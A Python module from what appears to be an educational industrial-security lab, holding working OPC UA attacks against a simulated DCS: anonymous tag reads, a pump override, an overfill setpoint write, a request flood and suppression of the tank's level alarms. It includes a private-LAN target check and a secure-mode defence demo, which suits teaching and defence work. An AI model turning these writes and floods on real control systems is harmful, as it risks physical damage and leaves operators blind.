"""Lab attacks on the simulated DCS over OPC UA. Run in a second terminal while --dcs and --admin --opcua run.

    python "FAULT OR ATTACK.py" --opcua-attack browse       read every tag with no login
    python "FAULT OR ATTACK.py" --opcua-attack pump-on      set the pump hand override: the console goes ATTACK
    python "FAULT OR ATTACK.py" --opcua-attack pump-off     release it
    python "FAULT OR ATTACK.py" --opcua-attack overfill     raise the level setpoint to 98 %
    python "FAULT OR ATTACK.py" --opcua-attack reset-fill   put it back
    python "FAULT OR ATTACK.py" --opcua-attack flood        keep the DCS busy with read requests for 20 s (denial of service)
    python "FAULT OR ATTACK.py" --opcua-attack silence      shelve the tank's level alarms (alarm suppression)
    python "FAULT OR ATTACK.py" --opcua-attack unsilence    put them back in service
    add  --opcua opc.tcp://192.168.1.50:4840/fault-or-attack/  to attack the control laptop across your own Wi-Fi

Why it works: the simulated DCS runs with no OPC UA security, like many installs in the field. OPC UA itself can
require a login, signing and encryption (and a real DCS should); the weakness is the setup, not the protocol.
Against a DCS started with --secure every attack here is refused, which is the point of the defence demo. With a
stolen console password (--opcua-password) the hacker can read but still not write: that account is read-only.
Safety: only this laptop or a private-LAN address is accepted, never the internet. Attack only your own lab DCS.
"""

from __future__ import annotations

import asyncio
from urllib.parse import urlsplit

from ..modbus.attacker import allowed_target
from . import default_url, require
from .security import CERT_DIR, CONSOLE, explain, secure_client
from .tags import FILL_TAG, FORCE_TAG, NAMESPACE, PROCESS_TAGS, SHELVE_TAG

ACTIONS = ("browse", "pump-on", "pump-off", "overfill", "reset-fill", "flood", "silence", "unsilence")
FLOOD_WORKERS = 8          # requests kept in flight at once during a flood


def run(action: str, url: str | None = None, level: float = 98.0, say=print, user: str | None = None,
        password: str | None = None, cert_dir=None, seconds: float = 20.0) -> bool:
    """Run one attack. Returns True if it got through, False if the DCS refused it (secure mode)."""
    if action not in ACTIONS:
        raise ValueError(f"Unknown OPC UA attack {action!r}. Choose from {list(ACTIONS)}")
    url = url or default_url()
    host = urlsplit(url).hostname or ""
    if not allowed_target(host):
        raise ValueError(f"Refusing to attack {host!r}: only this laptop (127.x.x.x) or a private-LAN address is "
                         "allowed. Attack only your own lab DCS, on a network you own.")
    require()
    return asyncio.run(_attack(action, url, level, say, (user or CONSOLE) if password else None, password,
                               cert_dir or CERT_DIR, seconds))


async def _flood(client, node, seconds: float, say) -> int:
    """Keep the DCS busy answering read requests for `seconds`."""
    loop = asyncio.get_running_loop()
    end, sent = loop.time() + seconds, 0

    async def worker():
        nonlocal sent
        while loop.time() < end:
            await client.read_attributes([node])
            sent += 1

    say(f"Flooding the DCS with read requests for {seconds:.0f} s ...")
    await asyncio.gather(*(worker() for _ in range(FLOOD_WORKERS)))
    say(f"Sent {sent} requests ({sent / seconds:.0f} a second). An overloaded DCS starts missing its own sensor "
        "updates: watch the console.")
    return sent


async def _attack(action: str, url: str, level: float, say, user: str | None, password: str | None,
                  cert_dir, seconds: float = 20.0) -> bool:
    from asyncua import Client, ua
    client = Client(url, timeout=4)
    try:
        if password:
            await secure_client(client, user, password, cert_dir)
        await client.connect()
    except Exception as e:
        msg = explain(e)
        if "REFUSED" in msg:
            say(msg)
            return False
        raise ConnectionError(f"cannot reach the DCS at {url} ({msg}). "
                              'Start it with: python "FAULT OR ATTACK.py" --dcs') from e
    try:
        try:
            idx = await client.get_namespace_index(NAMESPACE)
        except ValueError:
            raise ConnectionError(f"{url} is an OPC UA server, but not the Fault or Attack lab DCS") from None
        node = lambda tag: client.get_node(f"ns={idx};s={tag}")   # noqa: E731
        say(f"Connected to {url} " + (f"logged in as {user!r} (a stolen password)." if password
                                      else "with no username or password."))
        if action == "browse":
            tags = [t for t, _, _ in PROCESS_TAGS.values()] + [FORCE_TAG, FILL_TAG]
            values = await client.read_attributes([node(t) for t in tags])
            for tag, dv in zip(tags, values):
                shown = dv.Value.Value if dv.StatusCode.is_good() and dv.Value is not None else "(bad quality)"
                if isinstance(shown, float):
                    shown = f"{shown:.1f}"
                say(f"  {tag:<26} {shown}" + ("   <- writable" if tag in (FORCE_TAG, FILL_TAG, SHELVE_TAG) else ""))
            say("Every tag read anonymously: the DCS has no OPC UA security turned on." if not password else
                "Reading works with the console account; writing will not (it is read-only).")
        elif action == "flood":
            await _flood(client, node(PROCESS_TAGS["sensor"][0]), seconds, say)
        elif action in ("silence", "unsilence"):
            on = action == "silence"
            try:
                await node(SHELVE_TAG).write_value(ua.DataValue(ua.Variant(on, ua.VariantType.Boolean)))
            except Exception as e:
                say(explain(e, writing=True))
                return False
            say(f"Wrote {SHELVE_TAG} = {on}. " + ("The tank's level alarms are shelved: the operator will not see a "
                                                    "high level. Real attackers silence the alarms before they act. "
                                                    "Watch the console." if on else
                                                    "The level alarms are back in service."))
        elif action in ("pump-on", "pump-off"):
            on = action == "pump-on"
            try:
                await node(FORCE_TAG).write_value(ua.DataValue(ua.Variant(on, ua.VariantType.Boolean)))
            except Exception as e:
                say(explain(e, writing=True))
                return False
            say(f"Wrote {FORCE_TAG} = {on}. " + ("The pump now runs whatever the controller says: the tank keeps "
                                                   "filling. Watch the console." if on else
                                                   "The pump is back under the controller."))
        else:
            target = level if action == "overfill" else 60.0
            try:
                await node(FILL_TAG).write_value(ua.DataValue(ua.Variant(float(target), ua.VariantType.Double)))
            except Exception as e:
                say(explain(e, writing=True))
                return False
            say(f"Wrote {FILL_TAG} = {target:.0f} %." + (" The controller obeys and fills the tank nearly to the top."
                                                        if action == "overfill" else ""))
        return True
    finally:
        await client.disconnect()
